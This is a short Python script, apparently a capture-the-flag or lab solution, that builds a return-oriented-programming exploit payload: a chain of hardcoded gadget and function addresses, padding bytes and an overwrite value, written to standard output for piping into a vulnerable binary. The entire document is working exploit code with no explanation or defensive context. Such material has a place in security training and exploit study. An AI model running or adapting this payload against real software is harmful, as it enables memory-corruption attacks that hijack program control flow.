import sys
import struct

def p64(x):
    return struct.pack("<Q", x)

def p32(x):
    return struct.pack("<I", x)

rop = (
    p64(0x4018a3) +
    p64(4) +
    p64(0x4018a4) +
    p64(0x401677)
)

source = rop.ljust(128, b'A')

payload = source.ljust(256, b'B')
payload += p32(0xa8)

sys.stdout.buffer.write(payload)
